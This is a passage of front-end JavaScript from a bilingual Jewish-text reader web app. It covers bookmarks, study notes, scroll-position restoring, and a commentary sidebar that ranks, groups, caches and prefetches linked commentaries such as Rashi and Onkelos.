            // made through setState() (appState is state.js's store object).
            window.ShelahState?.setState({ currentView: appState.currentView });
            if (type !== 'history') closeAskHistoryPage();
            appState.readingState = {
                ...appState.readingState,
                last_type: type,
                last_value: value,
                last_label: label || value,
                last_opened_at: new Date().toISOString(),
            };
            if (!VIEWS_KEPT_OUT_OF_RECENT.has(type)) addRecentItem(appState.currentView);
            if (type === 'text') startReadingTracker();
            updateBookmarkButton();

            const routeKey = ROUTE_TYPE_FOR_VIEW[type];
            if (routeKey && !options.fromRoute && window.ShelahRouter) {
                window.ShelahRouter.pushRoute({ [routeKey]: value, ...readerDisplayRoutePatch() }, { exclusive: true });
            } else if (type === 'text') {
                syncReaderDisplayRoute();
            }
            syncDocumentTitle();
        }

        // Export/citation controls only make sense with an open text chapter
        // to export (buildCurrentCitationExportPayload() requires
        // currentView.type === 'text'); keep them out of the settings panel
        // on every other page instead of showing a control that just alerts.
        function updateExportControlsVisibility() {
            const showExport = appState.currentView?.type === 'text';
            document.querySelectorAll('.export-text-only').forEach((el) => {
                el.classList.toggle('hidden', !showExport);
            });
        }

        function updateBookmarkButton() {
            updateExportControlsVisibility();
            const current = appState.currentView;
            if (!current || !bookmarkCurrentBtn) {
                bookmarkCurrentBtn.textContent = t('shell.save_current');
                return;
            }

            const shelf = getShelfData();
            const key = `${current.type}:${current.value}`;
            const exists = shelf.bookmarks.some(i => `${i.type}:${i.value}` === key);
            bookmarkCurrentBtn.textContent = exists
                ? t('shell.saved')
                : t('shell.save_current');
            bookmarkCurrentBtn.classList.toggle('bg-emerald-700', exists);
            bookmarkCurrentBtn.classList.toggle('bg-navy', !exists);
        }

        function toggleBookmarkCurrent() {
            const current = appState.currentView;
            if (!current) return;

            const shelf = getShelfData();
            const key = `${current.type}:${current.value}`;
            const exists = shelf.bookmarks.some(i => `${i.type}:${i.value}` === key);

            if (exists) {
                shelf.bookmarks = shelf.bookmarks.filter(i => `${i.type}:${i.value}` !== key);
            } else {
                shelf.bookmarks.unshift(current);
                shelf.bookmarks = shelf.bookmarks.slice(0, 20);
            }

            saveShelfData(shelf);
            renderPersonalShelf();
            updateBookmarkButton();
        }

        function getSemanticBookmarkPayload() {
            const current = appState.currentView;
            if (current?.type !== 'text' || !String(current.value || '').trim()) {
                return null;
            }

            const segmentText = (Array.isArray(window.currentTextPayload?.lines)
                ? window.currentTextPayload.lines
                    .map((line) => {
                        if (!line || typeof line !== 'object') return '';
                        const preferred = isHebrewMode()
                            ? (line.he || line.en)
                            : (line.en || line.he);
                        return normalizeDisplayText(preferred || '');
                    })
                    .filter(Boolean)
                    .join(' ')
                    .trim()
                : '');

            if (!segmentText) {
                return null;
            }

            return {
                ref: String(current.value || '').trim(),
                label: String(current.label || current.value || '').trim(),
                segment_text: segmentText.slice(0, 6000),
                notes: '',
            };
        }

        function setSemanticBookmarkBusy(isBusy) {
            const semanticBookmarkButton = /** @type {HTMLButtonElement | null} */ (document.getElementById('semanticBookmarkBtn'));
            if (!semanticBookmarkButton) return;
            semanticBookmarkButton.disabled = Boolean(isBusy);
            semanticBookmarkButton.textContent = isBusy
                ? t('shell.saving_note')
                : t('shell.save_study_note');
        }

        async function saveSemanticBookmark() {
            const payload = getSemanticBookmarkPayload();
            if (!payload) {
                window.alert(t('shell.open_a_text_and_optionally_highlight'));
                return;
            }

            if (isClerkConfigured() && !window.Clerk?.user) {
                await handleSignIn();
                return;
            }

            setSemanticBookmarkBusy(true);
            try {
                let headers = await authHeaders({ 'Content-Type': 'application/json' });
                let response = await fetch('/api/bookmarks/semantic', {
                    method: 'POST',
                    headers,
                    body: JSON.stringify(payload),
                });

                if (response.status === 401) {
                    headers = await authHeaders({ 'Content-Type': 'application/json' });
                    response = await fetch('/api/bookmarks/semantic', {
                        method: 'POST',
                        headers,
                        body: JSON.stringify(payload),
                    });
                }

                const data = await response.json().catch(() => ({}));
                if (response.status === 401) {
                    window.alert(t('shell.please_sign_in_to_save_study'));
                    return;
                }
                if (!response.ok) {
                    throw new Error(data?.error || `HTTP ${response.status}`);
                }

                const summary = String(data?.item?.ai_summary || '').trim();
                const summaryError = String(data?.summary_error || '').trim();
                if (summary) {
                    window.alert(`${t('shell.study_note_saved_summary')} ${summary.slice(0, 260)}`);
                } else if (summaryError) {
                    window.alert(t('shell.study_note_saved_but_ai_summary'));
                } else {
                    window.alert(t('shell.study_note_saved'));
                }
            } catch (error) {
                window.alert(`${t('shell.could_not_save_study_note')} ${errorTail(error)}`);
            } finally {
                setSemanticBookmarkBusy(false);
            }
        }

        // NOTE (a11y): the active-row type label below used text-[#7a684f],
        // 4.48:1 against this row's active bg #f2eadc — just under the 4.5:1
        // AA text threshold. Darkened to #6f5e46 (5.22:1), same warm-brown family.
        function renderShelfList(items, bucket = 'recent') {
            if (!items.length) {
                return `<p class="text-xs italic text-slate-400">${t('shell.no_items_yet')}</p>`;
            }

            const current = appState.currentView;
            const currentKey = current ? `${current.type}:${current.value}` : '';
            const alignClass = isRtlMode() ? 'text-end' : 'text-start';

            return items.map((item) => {
                const itemKey = `${item.type}:${item.value}`;
                const isActive = Boolean(currentKey) && itemKey === currentKey;
                const displayLabel = getShelfDisplayLabel(item) || String(item.label || item.value || '').trim();
                const buttonClass = isActive
                    ? `shelf-open shelf-open-active w-full ${alignClass} px-2 py-1 rounded-sm border border-[#d7c8ad] bg-[#f2eadc] transition`
                    : `shelf-open w-full ${alignClass} px-2 py-1 rounded-sm hover:bg-slate-100 transition`;

                return `
                    <button class="${buttonClass}"
                        data-type="${escapeHtml(item.type)}"
                        data-value="${escapeHtml(item.value)}"
                        data-shelf-bucket="${escapeHtml(bucket)}"
                        data-label="${escapeHtml(item.label || item.value)}">
                        <span class="shelf-label text-xs ${isActive ? 'text-[#4f4130] font-semibold' : 'text-slate-700'} block" title="${escapeHtml(displayLabel)}">${escapeHtml(displayLabel)}</span>
                        <span class="text-[10px] ${isActive ? 'text-[#6f5e46]' : 'text-slate-400'}">${escapeHtml(uiTypeLabel(item.type))}</span>
                    </button>
                `;
            }).join('');
        }

        function renderPersonalShelf() {
            const shelf = getShelfData();
            personalShelf.innerHTML = `
                <div class="space-y-4">
                    <div>
                        <div class="flex justify-between items-center mb-2">
                            <h4 class="text-xs font-bold text-slate-500">${t('shell.bookmarks')}</h4>
                        </div>
                        <div class="space-y-1">${renderShelfList(shelf.bookmarks.slice(0, 6), 'bookmarks')}</div>
                    </div>
                    <div>
                        <div class="flex justify-between items-center mb-2">
                            <h4 class="text-xs font-bold text-slate-500">${t('shell.recent')}</h4>
                            <button type="button" class="text-[10px] text-slate-400 hover:text-slate-700" data-action="clear-recents">${t('shell.clear')}</button>
                        </div>
                        <p class="text-[10px] text-slate-400 mb-1">${t('shell.right_click_an_item_to_remove')}</p>
                        <div class="space-y-1">${renderShelfList(shelf.recent.slice(0, 6), 'recent')}</div>
                    </div>
                </div>
            `;
            renderContinueReading();
        }

        function getNormalizedReaderLayout(layout = appState.prefs.readerLayout) {
            if (layout === 'stacked') {
                return 'interleaved';
            }

            const supportedLayouts = ['bilingual', 'bilingual-reverse', 'interleaved', 'english', 'hebrew'];
            const normalized = supportedLayouts.includes(layout) ? layout : 'bilingual';

            // Side-by-side dual columns are not readable on narrow mobile viewports.
            if (isMobileViewport() && (normalized === 'bilingual' || normalized === 'bilingual-reverse')) {
                return 'interleaved';
            }

            return normalized;
        }

        function isDualColumnReaderLayout(layout = appState.prefs.readerLayout) {
            const normalized = getNormalizedReaderLayout(layout);
            return normalized === 'bilingual' || normalized === 'bilingual-reverse';
        }

        // Finds the reader chunk nearest the viewport's top edge (the first one
        // whose bottom hasn't scrolled past it yet) and a tracking key for it.
        function getReaderScrollAnchor() {
            const chain = getCurrentTextPayloadChain();
            const chunkEls = document.querySelectorAll('#readerSources [data-text-chunk-index]');
            for (const el of chunkEls) {
                const rect = el.getBoundingClientRect();
                if (rect.bottom > 0) {
                    const chunk = chain[Number(el.dataset.textChunkIndex)];
                    const refKey = getRefTrackingKey(chunk?.ref || chunk?.title || '');
                    if (refKey) return { el, refKey, viewportTop: rect.top };
                    break;
                }
            }
            return null;
        }

        function captureReaderScrollState() {
            const target = getPrimaryScrollElement();
            const pageTarget = target === document.documentElement || target === document.body;
            const top = getPrimaryScrollTop();

            // Anchor to a specific chunk rather than a raw pixel offset.
            // loadPreviousTextChunk() prepends a new chunk above the current
            // one, which pushes every already-rendered chunk (and whatever
            // scrollTop used to line up with them) down by the prepended
            // chunk's height; restoring the old raw scrollTop after that lands
            // on unrelated, much-earlier content -- the "scrolling up jumps
            // several passages" bug. Restoring the SAME chunk to the SAME
            // position relative to the viewport, instead of the same pixel
            // offset, keeps the same text in view regardless of how much was
            // prepended above it (and is a no-op for appends, since nothing
            // above the anchor moves).
            const anchor = getReaderScrollAnchor();

            return {
                pageTarget,
                top,
                anchorRefKey: anchor?.refKey || null,
                anchorViewportTop: anchor?.viewportTop ?? null,
            };
        }

        function restoreReaderScrollState(state) {
            if (!state) return;

            const target = state.pageTarget
                ? (document.scrollingElement || document.documentElement)
                : getPrimaryScrollElement();
            const pageTarget = target === document.documentElement || target === document.body;

            let nextTop = state.top;

            if (state.anchorRefKey) {
                const chain = getCurrentTextPayloadChain();
                const chunkEls = document.querySelectorAll('#readerSources [data-text-chunk-index]');
                for (const el of chunkEls) {
                    const chunk = chain[Number(el.dataset.textChunkIndex)];
                    const refKey = getRefTrackingKey(chunk?.ref || chunk?.title || '');
                    if (refKey === state.anchorRefKey) {
                        const currentTop = pageTarget ? (window.pageYOffset || 0) : target.scrollTop;
                        const newViewportTop = el.getBoundingClientRect().top;
                        nextTop = currentTop + (newViewportTop - state.anchorViewportTop);
                        break;
                    }
                }
            }

            const max = pageTarget
                ? Math.max(0, (document.documentElement.scrollHeight || 0) - window.innerHeight)
                : Math.max(0, target.scrollHeight - target.clientHeight);
            const clampedTop = Math.max(0, Math.min(max, Math.round(nextTop || 0)));

            if (pageTarget) {
                window.scrollTo({ top: clampedTop, behavior: 'instant' });
                return;
            }

            target.scrollTo({ top: clampedTop, behavior: 'instant' });
        }

        function formatSegmentLabel(segment, idx) {
            const fallback = String(idx + 1);
            if (!segment) return fallback;

            const raw = String(segment).trim();
            if (!raw) return fallback;

            const parts = raw.split('.').filter(Boolean);
            const lastPart = parts.at(-1) || raw;
            const digitMatch = /\d+/.exec(lastPart);

            if (digitMatch && Number.isFinite(Number(digitMatch[0]))) {
                return String(Number(digitMatch[0]));
            }

            return fallback;
        }

        function buildSegmentReference(baseRef, segmentPath) {
            const ref = String(baseRef || '').trim();
            const segment = String(segmentPath || '').trim();
            if (!ref) return '';
            if (!segment) return ref;

            const parts = segment.split('.').filter(Boolean);
            const leaf = parts.at(-1) || '';
            if (!leaf) return ref;

            if (ref.includes(':')) {
                return ref;
            }

            // Most Tanakh/Torah style refs resolve as chapter:verse from a chapter base ref.
            return `${ref}:${leaf}`;
        }

        function resetSelectionInsights(message = '') {
            if (!selectionInsightsBody || !selectionInsightsHint) return;
            selectionInsightsHint.textContent = message
                || t('shell.highlight_a_passage_to_load_linked');
            selectionInsightsBody.innerHTML = '';
        }

        const READER_COMMENTARY_HINT_KEY = 'shelahCommentaryHintSeen';

        // One-time "there's something here" pulse on the reader topbar's
        // Commentary button (see .reader-topbar-commentary-hint-dot in
        // style.css) -- cleared the first time commentary actually becomes
        // available, whether the user found it via a real text selection or
        // by clicking the button itself.
        function markCommentaryHintSeen() {
            if (readerCommentaryTopBarBtn) {
                readerCommentaryTopBarBtn.classList.remove('has-hint');
            }
            try {
                localStorage.setItem(READER_COMMENTARY_HINT_KEY, '1');
            } catch {
                // Private browsing / storage disabled -- pulse just won't persist across reloads.
            }
        }

        function updateCommentaryHintVisibility() {
            if (!readerCommentaryTopBarBtn) return;
            let seen = false;
            try {
                seen = Boolean(localStorage.getItem(READER_COMMENTARY_HINT_KEY));
            } catch {
                seen = false;
            }
            readerCommentaryTopBarBtn.classList.toggle('has-hint', !seen);
        }

        function setCommentaryAvailability(hasAvailable) {
            commentaryAvailableForCurrentSelection = Boolean(hasAvailable);
            if (commentaryAvailableForCurrentSelection) {
                markCommentaryHintSeen();
            }
        }

        function clearSelectionCommentaryState() {
            selectionCommentaryState.groupedCommentaries = [];
            selectionCommentaryState.wordInfo = null;
            selectionCommentaryState.selectedText = '';
            selectionCommentaryState.activeCommentaryRef = '';
            selectionCommentaryState.mode = 'selection';
            selectionCommentaryState.readingRef = '';
            selectionCommentaryState.pasukRef = '';
            selectionCommentaryState.pinned = false;
            clearCommentarySelectedRow();
            setCommentaryAvailability(false);
        }

        function isCommentaryEligiblePrimaryText() {
            const categories = Array.isArray(window.currentTextPayload?.categories)
                ? window.currentTextPayload.categories
                : [];
            if (!categories.length) return false;

            const categoryBlob = categories
                .map((item) => String(item || '').toLowerCase())
                .join(' ');

            return /(tanakh|torah|prophets|writings|mishnah|talmud)/.test(categoryBlob);
        }

        function hideSelectionInsights() {
            selectionInsights?.classList.add('hidden');
        }

        function showSelectionInsights() {
            selectionInsights?.classList.remove('hidden');
        }

        function collapseCommentaryPanel() {
            clearSelectionCommentaryState();
            hideSelectionInsights();
            if (isMobileViewport()) {
                if (rightSidebar?.classList.contains('mobile-open')) {
                    closeMobilePanels();
                }
                return;
            }
            setSidebarVisibility('right', false);
        }

        // Sefaria links a commentary one passage at a time ("Rashi on Genesis
        // 1:1:1", ":2", ":3"), but those passages are one comment on the verse.
        // It is listed once, under the ref without the passage number ("Rashi
        // on Genesis 1:1"), and that ref's own text holds all of its passages.
        const COMMENTARY_PASSAGE_RE = /^(\d+[ab]?:\d+)((?::\d+(?:-\d+)?)+)$/;
        const COMMENTARY_PASSAGE_RANGE_LIMIT = 1000;

        // The ref a passage belongs to, how many numbers it dropped, and the
        // passage numbers it names (a ":9-11" range names three; null for a ref
        // that is not a passage or for one nested deeper than a single number).
        function splitCommentaryPassage(raw) {
            const cut = raw.lastIndexOf(' ') + 1;
            const match = COMMENTARY_PASSAGE_RE.exec(raw.slice(cut));
            if (!match) return { ref: raw, depth: 0, passages: null };
            const tail = match[2].slice(1).split(':');
            let passages = null;
            if (tail.length === 1) {
                const [from, to = from] = tail[0].split('-').map(Number);
                passages = to >= from && to - from < COMMENTARY_PASSAGE_RANGE_LIMIT
                    ? Array.from({ length: to - from + 1 }, (_, index) => from + index)
                    : [from];
            }
            return { ref: raw.slice(0, cut) + match[1], depth: tail.length, passages };
        }

        // ref -> the passage numbers the links name (a Set), or null when the
        // ref is linked whole. A section can hold passages that belong to other
        // verses, so a view shows only the ones that were linked.
        const commentaryLinkedPassages = new Map();

        function noteLinkedPassages(linked, ref, passages) {
            if (passages === null) {
                linked.set(ref, null);
                return;
            }
            if (linked.get(ref) === null) return;
            const known = linked.get(ref) || new Set();
            passages.forEach((number) => known.add(number));
            linked.set(ref, known);
        }

        // Sefaria's Hebrew ref of the first passage, without its passage numbers.
        function hebrewRefWithoutPassages(heRef, depth) {
            const raw = String(heRef || '').trim();
            const parts = raw.split(':');
            return parts.length > depth ? parts.slice(0, parts.length - depth).join(':') : '';
        }

        function extractCommentaryRefs(linkData) {
            if (!linkData || typeof linkData !== 'object') return [];

            const refs = [];
            const seen = new Set();
            const linked = new Map();

            // Commentary before Targum before Midrash, whatever order the
            // payload's keys arrive in. "Quoting Commentary" is works that
            // cite this verse while commenting on another one -- not a
            // commentary on it. The list used to stop at the first 24 refs,
            // which on Genesis 1:1 kept six commentators and dropped Rashi.
            const categoryRank = (category) => {
                const name = String(category || '');
                if (/quoting/i.test(name)) return -1;
                if (/^commentary$/i.test(name)) return 0;
                if (/commentary|supercommentary|parshan/i.test(name)) return 1;
                if (/targum/i.test(name)) return 2;
                if (/midrash/i.test(name)) return 3;
                return -1;
            };
            Object.entries(linkData)
                .map(([category, items]) => ({ rank: categoryRank(category), items }))
                .filter(({ rank, items }) => rank >= 0 && Array.isArray(items))
                .sort((a, b) => a.rank - b.rank)
                .forEach(({ items }) => {
                    items.forEach((item) => {
                        const raw = String(item?.ref || '').trim();
                        if (!raw) return;
                        const split = splitCommentaryPassage(raw);
                        const { ref, depth } = split;
                        // The sidebar endpoint folds a commentary's passage links
                        // into its section and lists the linked numbers.
                        const listed = !depth && Array.isArray(item?.passages)
                            ? item.passages.map(Number).filter(Number.isFinite)
                            : null;
                        const passages = listed?.length ? listed : split.passages;
                        noteLinkedPassages(linked, ref, passages);
                        const key = ref.toLowerCase();
                        if (seen.has(key)) return;
                        seen.add(key);
                        refs.push(ref);
                        const heRef = depth ? hebrewRefWithoutPassages(item?.heRef, depth) : String(item?.heRef || '').trim();
                        const en = String(item?.collectiveTitle?.en || '').trim();
                        const he = String(item?.collectiveTitle?.he || '').trim();
                        if (heRef || en || he) commentaryRefMeta.set(ref, { heRef, en, he });
                    });
                });
            linked.forEach((passages, ref) => commentaryLinkedPassages.set(ref, passages));

            // Safety bound only: a Talmud daf can carry thousands of links.
            return refs.slice(0, COMMENTARY_REF_LIMIT);
        }

        const COMMENTARY_REF_LIMIT = 800;

        // Commentators readers look for first; everything else follows in
        // link-category order (commentary, targum, midrash), then A-Z.
        const COMMENTARY_PRIORITY = [
            'Rashi', 'Onkelos', 'Ramban', 'Ibn Ezra', 'Rashbam', 'Sforno', 'Radak', 'Or HaChaim',
            'Kli Yakar', "Ba'al HaTurim", 'Rabbeinu Bahya', 'Chizkuni', "Da'at Zekenim", 'Abarbanel',
            'Malbim', 'Haamek Davar', 'Siftei Chakhamim', 'Mizrachi', 'Gur Aryeh', 'Torah Temimah',
            'Rav Hirsch', 'Shadal', 'Steinsaltz',
            'Bartenura', 'Tosafot Yom Tov', 'Rambam', 'Ikar Tosafot Yom Tov', 'Tosafot', 'Rashba',
            'Ritva', 'Maharsha', 'Mishnah Berurah', 'Magen Avraham', 'Turei Zahav', "Ba'er Hetev",
            'Beur HaGra', "Sha'arei Teshuvah",
        ];
        const COMMENTARY_PRIORITY_RANK = new Map(COMMENTARY_PRIORITY.map((name, index) => [name.toLowerCase(), index]));

        // Sephardi and Mizrahi readers see the Kaf HaChayim just ahead of the
        // Mishnah Berurah on a Shulchan Arukh page (an Ashkenazi reader keeps
        // the shared order, which the server's preload also follows).
        const SEPHARDI_HALACHA_FIRST = ['kaf hachayim', 'ben ish hai'];
        function commentaryRank(base) {
            if ((window.ShelahState?.getMinhag?.() || 'sephardi') !== 'ashkenazi') {
                const early = SEPHARDI_HALACHA_FIRST.indexOf(base);
                if (early !== -1) return COMMENTARY_PRIORITY_RANK.get('mishnah berurah') - 1 + (early + 1) / 10;
            }
            return COMMENTARY_PRIORITY_RANK.has(base) ? COMMENTARY_PRIORITY_RANK.get(base) : Infinity;
        }

        function getCommentaryAuthorBase(ref) {
            const raw = String(ref || '').trim();
            const sefariaTitle = commentaryRefMeta.get(raw)?.en;
            // Sefaria titles the Targum per book ("Onkelos Genesis"); one
            // "Onkelos" key ranks and groups it across the Chumash.
            if (sefariaTitle) return sefariaTitle.replace(/^Onkelos\s+(?:Genesis|Exodus|Leviticus|Numbers|Deuteronomy)$/i, 'Onkelos');
            const onMatch = /^([^,\s]+(?:\s+[^,\s]+)*?)\s+on\s+/i.exec(raw);
            if (onMatch?.[1]) return onMatch[1].trim();
            // "Bereshit Rabbah 1:5", "Targum Neofiti 1:1": drop the section
            // numbers so every passage of one work lands in one group.
            const base = raw.split(',')[0]?.trim() || raw;
            return base.replace(TRAILING_SECTION_RE, '$1').trim() || base;
        }

        function commentaryBucket(ref) {
            if (/\son\s/i.test(ref)) return 0;
            if (/^(?:onkelos|targum|tafsir)\b/i.test(ref)) return 1;
            return 2;
        }

        // Bounded caches for the commentary sidebar -- reselecting the same
        // passage/commentary previously re-ran the full network chain every
        // time (Sefaria fetch + on-demand translation on the backend, see
        // backend/helpers.py::_fill_missing_english_lines), which was the
        // main contributor to the sidebar feeling "extremely slow and
        // unresponsive." Same bounded-eviction shape as textPayloadCache
        // above (cacheTextPayload) for consistency.
        const commentaryLinksCache = new Map();
        const commentaryTextCache = new Map();

        function _cacheBounded(map, key, value, max = 140) {
            if (!key) return;
            map.set(key, value);
            if (map.size <= max) return;
            const firstKey = map.keys().next().value;
            if (firstKey !== undefined) map.delete(firstKey);
        }

        async function fetchCommentaryLinksWithFallback(refCandidates) {
            const candidates = Array.isArray(refCandidates) ? refCandidates : [];
            const seen = new Set();
            const normalizedCandidates = [];

            for (const candidate of candidates) {
                const normalized = String(candidate || '').replace(/\s+/g, ' ').trim();
                if (!normalized) continue;
                const normalizedKey = normalized.toLowerCase();
                if (seen.has(normalizedKey)) continue;
                seen.add(normalizedKey);
                normalizedCandidates.push(normalized);
            }

            if (!normalizedCandidates.length) {
                return { links: {}, resolvedRef: '' };
            }

            // Walk the candidates in priority order (segment ref before
            // whole-verse before chapter-level fallback) and stop at the first
            // that has commentary. They used to all be requested at once, which
            // meant every selection also pulled the chapter's links -- ~1MB on
            // Sefaria -- although the verse itself nearly always has some.
            for (const normalized of normalizedCandidates) {
                const result = await fetchCommentaryLinks(normalized);
                if (result) return result;
            }
            return { links: {}, resolvedRef: '' };
        }

        // In-flight de-duplication: a pointerdown prefetch and the selection
        // lookup that follows it ~150ms later share one request.
        const commentaryLinksInflight = new Map();

        function httpStatusError(status) {
            return Object.assign(new Error(`HTTP ${status}`), { status });
        }

        // The sidebar endpoint serves just the commentary/targum/midrash refs,
        // cached on the server (backend/sidebar_bundle.py) -- a fraction of the
        // full /links payload (Genesis 1:1: 230KB against 700KB, every other
        // category dropped). The full payload remains the fallback if it is
        // unavailable, but not when it rate-limits us.
        async function fetchCommentaryLinksPayload(normalized) {
            try {
                const resp = await regionFetch(`/api/sidebar/${encodeURIComponent(normalized)}?stage=links`);
                if (resp.ok) return (await resp.json())?.links || {};
                if (resp.status === 429) throw httpStatusError(429);
            } catch (/** @type {any} */ err) {
                if (err?.status === 429) throw err;
            }
            const resp = await fetch(`/api/text/${encodeURIComponent(normalized)}/links`);
            if (!resp.ok) throw httpStatusError(resp.status);
            return await resp.json();
        }

        // Resolves to {links, resolvedRef} (null when the ref has no
        // commentary) and rejects, with the HTTP status when there was one, if
        // the request failed. The cache and the in-flight map are shared by
        // the selection lookup, the pointer-down prefetch and the preloader.
        function requestCommentaryLinks(normalized) {
            if (commentaryLinksCache.has(normalized)) {
                return Promise.resolve(commentaryLinksCache.get(normalized));
            }
            if (commentaryLinksInflight.has(normalized)) {
                return commentaryLinksInflight.get(normalized);
            }
            const request = (async () => {
                const payload = await fetchCommentaryLinksPayload(normalized);
                const refs = extractCommentaryRefs(payload);
                const result = refs.length ? { links: payload, resolvedRef: normalized } : null;
                _cacheBounded(commentaryLinksCache, normalized, result, 300);
                return result;
            })().finally(() => commentaryLinksInflight.delete(normalized));
            commentaryLinksInflight.set(normalized, request);
            return request;
        }

        function fetchCommentaryLinks(normalized) {
            return requestCommentaryLinks(normalized).catch(() => null);
        }

        // Commentary text, fetched WITHOUT on-demand translation first so the
        // Sefaria text paints immediately; the backend's machine-translation
        // pass (helpers.py::_fill_missing_english_lines, up to ~1.2s) only
        // runs afterwards, and only when some lines actually lack English.
        const commentaryTextInflight = new Map();

        function commentaryNeedsTranslation(data) {
            const lines = Array.isArray(data?.lines) ? data.lines : [];
            return lines.some((line) => String(line?.he || '').trim() && !String(line?.en || '').trim());
        }

        function fetchCommentaryText(ref, { translate = false } = {}) {
            const cacheKey = translate ? `${ref}\u0000t` : ref;
            if (commentaryTextCache.has(cacheKey)) {
                return Promise.resolve(commentaryTextCache.get(cacheKey));
            }
            // A translated payload is a superset of the plain one.
            if (!translate && commentaryTextCache.has(`${ref}\u0000t`)) {
                return Promise.resolve(commentaryTextCache.get(`${ref}\u0000t`));
            }
            if (commentaryTextInflight.has(cacheKey)) {
                return commentaryTextInflight.get(cacheKey);
            }
            const request = (async () => {
                try {
                    const resp = await fetch(`/api/text/${encodeURIComponent(ref)}?autotranslate=${translate ? 1 : 0}`);
                    const data = await resp.json();
                    if (!resp.ok || data?.error) {
                        throw new Error(data?.error || `HTTP ${resp.status}`);
                    }
                    _cacheBounded(commentaryTextCache, cacheKey, data, 320);
                    return data;
                } finally {
                    commentaryTextInflight.delete(cacheKey);
                }
            })();
            commentaryTextInflight.set(cacheKey, request);
            return request;
        }

        // The text of the main commentators on one verse, in one cached request
        // (stage=texts of the sidebar endpoint), filled into the same cache the
        // chooser reads: opening one of them paints from memory, with its
        // translation, instead of two sequential round trips. Passages the
        // server did not translate go under the plain key, so opening them still
        // runs the on-demand translation.
        const sidebarTextsInflight = new Map();
        const sidebarTextsDone = new Map();

        function loadSidebarTexts(ref) {
            if (sidebarTextsDone.has(ref)) return Promise.resolve();
            if (sidebarTextsInflight.has(ref)) return sidebarTextsInflight.get(ref);
            const request = (async () => {
                const resp = await regionFetch(`/api/sidebar/${encodeURIComponent(ref)}?stage=texts`);
                if (!resp.ok) throw httpStatusError(resp.status);
                const payload = await resp.json();
                const texts = payload?.texts && typeof payload.texts === 'object' ? payload.texts : {};
                Object.entries(texts).forEach(([commentaryRef, data]) => {
                    if (!data || !Array.isArray(data.lines)) return;
                    const key = data.translation_attempted ? `${commentaryRef}\u0000t` : commentaryRef;
                    _cacheBounded(commentaryTextCache, key, data, 320);
                });
                _cacheBounded(sidebarTextsDone, ref, true, 300);
            })().finally(() => sidebarTextsInflight.delete(ref));
            sidebarTextsInflight.set(ref, request);
            return request;
        }

        // Intent prefetch for the commentary chooser: a short hover dwell,
        // keyboard focus, or the press itself starts the text request before
        // the click lands. Deliberately not "prefetch the whole list" --
        // /api/text/* sits in the 30/min "fanout" rate-limit class
        // (backend/rate_limit.py), shared with the reader's own chunk loads.
        let commentaryHoverPrefetchTimer = null;
        function prefetchCommentaryText(ref) {
            const normalized = String(ref || '').trim();
            if (!normalized) return;
            fetchCommentaryText(normalized).catch(() => { });
        }

        function commentaryButtonFromEvent(event) {
            const button = /** @type {Element} */ (event.target)?.closest?.('[data-commentary-ref]');
            return button && selectionInsightsBody?.contains(button) ? button : null;
        }

        function wireCommentaryIntentPrefetch() {
            if (!selectionInsightsBody || selectionInsightsBody.dataset.prefetchBound === '1') return;
            selectionInsightsBody.dataset.prefetchBound = '1';
            selectionInsightsBody.addEventListener('pointerover', (event) => {
                const button = commentaryButtonFromEvent(event);
                clearTimeout(commentaryHoverPrefetchTimer);
                if (!button) return;
                commentaryHoverPrefetchTimer = setTimeout(() => prefetchCommentaryText(button.dataset.commentaryRef), 90);
            });
            ['pointerdown', 'focusin'].forEach((type) => {
                selectionInsightsBody.addEventListener(type, (event) => {
                    const button = commentaryButtonFromEvent(event);
                    if (button) prefetchCommentaryText(button.dataset.commentaryRef);
                });
            });
            // Opening an author group prefetches its first entry.
            selectionInsightsBody.addEventListener('toggle', (event) => {
                const details = event.target;
                if (!(details instanceof HTMLDetailsElement) || !details.open) return;
                fillCommentaryGroup(details);
                const first = details.querySelector('[data-commentary-ref]');
                if (first) prefetchCommentaryText(first.dataset.commentaryRef);
            }, true);
        }

        function getCommentaryAuthorLabel(ref) {
            const raw = String(ref || '').trim();
            if (!raw) return t('shell.unknown_commentator');
            const sefariaHe = isHebrewMode() ? commentaryRefMeta.get(raw)?.he : '';
            return sefariaHe || getCommentaryAuthorDisplayName(getCommentaryAuthorBase(raw));
        }

        function groupCommentaryRefsByAuthor(refs) {
            if (!Array.isArray(refs) || !refs.length) return [];

            const byAuthor = new Map();
            refs.forEach((ref) => {
                const author = getCommentaryAuthorLabel(ref);
                const authorKey = normalizeLibraryLookupKey(author || ref) || String(author || ref).toLowerCase();
                if (!byAuthor.has(authorKey)) {
                    const base = getCommentaryAuthorBase(ref).toLowerCase();
                    byAuthor.set(authorKey, {
                        author,
                        refs: [],
                        rank: commentaryRank(base),
                        bucket: commentaryBucket(ref),
                    });
                }
                byAuthor.get(authorKey).refs.push(ref);
            });

            return Array.from(byAuthor.values())
                .sort((a, b) => (a.rank - b.rank) || (a.bucket - b.bucket)
                    || String(a.author).localeCompare(String(b.author), undefined, { numeric: true }))
                .map((entry) => ({
                    author: entry.author,
                    refs: entry.refs
                        .filter(Boolean)
                        .sort((a, b) => String(a).localeCompare(String(b), undefined, { numeric: true })),
                }));
        }

        function renderCommentaryChooser(groupedCommentaries) {
            if (!Array.isArray(groupedCommentaries) || !groupedCommentaries.length) {
                return `<p class="text-xs text-slate-500 italic">${t('shell.no_linked_commentaries_found_for_this')}</p>`;
            }

            // A verse can link hundreds of passages (Genesis 1:1: ~700 in ~95
            // groups), so each group's buttons are built when it is opened.
            renderedCommentaryGroups = groupedCommentaries;
            // A commentator with one passage is the passage: one tap opens it.
            return groupedCommentaries.map((group, index) => (group.refs.length === 1 ? `
                    <button type="button" data-onclick="openCommentaryInline" data-onclick-arg="${encodeURIComponent(group.refs[0])}" data-onclick-encoding="uri"
                        data-commentary-ref="${escapeHtml(group.refs[0])}" data-commentary-single="${index}"
                        class="commentary-group commentary-single w-full rounded-lg border border-slate-200 bg-slate-50 hover:bg-slate-100 text-sm font-semibold text-slate-700 flex items-center justify-between gap-2 text-start">
                        <span>${escapeHtml(group.author)}</span>
                        <svg class="commentary-single__go h-3.5 w-3.5 shrink-0 text-slate-500" viewBox="0 0 256 256" fill="currentColor" aria-hidden="true"><path d="M181.66,133.66l-80,80a8,8,0,0,1-11.32-11.32L164.69,128,90.34,53.66a8,8,0,0,1,11.32-11.32l80,80A8,8,0,0,1,181.66,133.66Z"/></svg>
                    </button>
                ` : `
                    <details class="commentary-group rounded-lg border border-slate-200 bg-slate-50 p-2" data-commentary-group="${index}">
                        <summary class="cursor-pointer text-sm font-semibold text-slate-700 flex items-center justify-between">
                            <span>${escapeHtml(group.author)}</span>
                            <span class="text-[11px] text-slate-500">${group.refs.length}</span>
                        </summary>
